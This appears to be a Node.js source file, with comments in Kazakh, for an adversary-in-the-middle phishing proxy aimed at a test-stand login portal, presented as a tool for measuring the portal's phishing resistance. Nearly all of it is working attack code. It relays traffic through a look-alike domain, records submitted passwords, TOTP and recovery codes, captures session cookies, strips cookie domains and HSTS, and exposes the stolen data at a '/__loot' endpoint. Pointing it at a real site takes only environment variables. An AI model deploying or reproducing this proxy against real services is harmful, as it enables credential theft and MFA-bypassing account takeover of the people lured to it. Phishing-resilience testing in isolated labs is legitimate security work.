// ТЕК ОҚШАУЛАНҒАН СТЕНДКЕ АРНАЛҒАН. Adversary-in-the-Middle (AitM) фишинг проксиі.
// Мақсаты – өз порталымыздың фишингке төзімділігін өлшеу (ATT&CK: T1557, T1566.002, T1539).
// Жұмыс принципі: құрбан ұқсас доменге (auth-sapar.test) кіреді, прокси барлық сұрауларды
// нақты сайтқа (auth.sapar.test) жеткізеді, жолай логин/құпиясөз/TOTP кодын және сессия cookie-ін жазып алады.
const http = require('node:http');
const https = require('node:https');
const fs = require('node:fs');

const CAPTURE_PATHS = new Set(['/login', '/login/totp', '/login/recovery']);
const TEXT_TYPES = /text\/html|application\/json|text\/javascript|application\/javascript|text\/css/;
const HOP_HEADERS = new Set(['connection', 'keep-alive', 'transfer-encoding', 'upgrade', 'proxy-connection', 'te', 'trailer', 'host', 'content-length', 'accept-encoding']);

function rewriteBody(str, realHost, phishHost) {
  return str.split(realHost).join(phishHost);
}

function rewriteSetCookie(header) {
  return header
    .split(';')
    .map((p) => p.trim())
    .filter((p) => !/^domain=/i.test(p))
    .join('; ');
}

// Нақты сайтқа сұрау жіберу (Host тақырыбын нақты доменге қоямыз; TLS SNI да нақты домен)
function forward(upstream, method, url, headers, body, realHost) {
  const u = new URL(upstream);
  const lib = u.protocol === 'https:' ? https : http;
  return new Promise((resolve, reject) => {
    const r = lib.request(
      { hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80), path: url, method, headers: { ...headers, 'content-length': body.length }, servername: realHost },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks) }));
      }
    );
    r.on('error', reject);
    r.end(body);
  });
}

function isStandClient(addr) {
  const a = String(addr || '').replace(/^::ffff:/, '');
  return a === '127.0.0.1' || a === '::1' || a.startsWith('10.10.0.');
}

function createPhish({ upstream, realHost, phishHost, lootFile = null }) {
  const loot = [];
  const record = (entry) => {
    const e = { ts: Date.now(), ...entry };
    loot.push(e);
    if (lootFile) fs.appendFileSync(lootFile, JSON.stringify(e) + '\n');
  };

  return http.createServer(async (req, res) => {
    try {
      // Шабуылдаушының «әкімші» нүктесі – ұсталған деректерді алу (тек стенд ішінен)
      if (req.url.startsWith('/__loot')) {
        if (!isStandClient(req.socket.remoteAddress)) return res.writeHead(404).end();
        if (req.method === 'POST' && req.url === '/__loot/clear') {
          loot.length = 0;
          return res.writeHead(200, { 'content-type': 'application/json' }).end('{"ok":true}');
        }
        return res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify(loot));
      }

      const chunks = [];
      for await (const c of req) chunks.push(c);
      const body = Buffer.concat(chunks);
      const path = req.url.split('?')[0];

      if (req.method === 'POST' && CAPTURE_PATHS.has(path) && /urlencoded/.test(req.headers['content-type'] || '')) {
        const fields = Object.fromEntries(new URLSearchParams(body.toString('utf8')));
        delete fields._csrf;
        record({ type: 'creds', path, fields });
      }

      // Сұрау тақырыптарын нақты сайтқа сәйкестендіру
      const headers = {};
      for (const [k, v] of Object.entries(req.headers)) {
        if (HOP_HEADERS.has(k)) continue;
        headers[k] = typeof v === 'string' ? rewriteBody(v, phishHost, realHost) : v;
      }
      headers.host = realHost;
      headers['accept-encoding'] = 'identity';

      const upRes = await forward(upstream, req.method, req.url, headers, body, realHost);

      const outHeaders = {};
      for (const [k, v] of Object.entries(upRes.headers)) {
        if (['content-length', 'content-encoding', 'transfer-encoding', 'connection', 'keep-alive', 'strict-transport-security', 'set-cookie'].includes(k)) continue;
        outHeaders[k] = k === 'location' ? rewriteBody(String(v), realHost, phishHost) : v;
      }
      const cookies = upRes.headers['set-cookie'] || [];
      if (cookies.length) {
        outHeaders['set-cookie'] = cookies.map(rewriteSetCookie);
        for (const c of cookies) {
          const m = /^sid=([^;]+)/.exec(c);
          if (m) record({ type: 'cookie', name: 'sid', value: m[1], path });
        }
      }

      let buf = upRes.body;
      if (TEXT_TYPES.test(upRes.headers['content-type'] || '')) {
        buf = Buffer.from(rewriteBody(buf.toString('utf8'), realHost, phishHost), 'utf8');
      }
      outHeaders['content-length'] = String(buf.length);
      res.writeHead(upRes.status, outHeaders);
      res.end(req.method === 'HEAD' ? undefined : buf);
    } catch (e) {
      console.error('phish error:', e.message);
      if (!res.headersSent) res.writeHead(502);
      res.end();
    }
  });
}

if (require.main === module) {
  const server = createPhish({
    upstream: process.env.UPSTREAM || 'https://auth.sapar.test',
    realHost: process.env.REAL_HOST || 'auth.sapar.test',
    phishHost: process.env.PHISH_HOST || 'auth-sapar.test',
    lootFile: process.env.LOOT_FILE || null,
  });
  server.listen(4000, () => console.log('phish proxy :4000 (стенд ішінде ғана)'));
}

module.exports = { createPhish, rewriteBody, rewriteSetCookie };
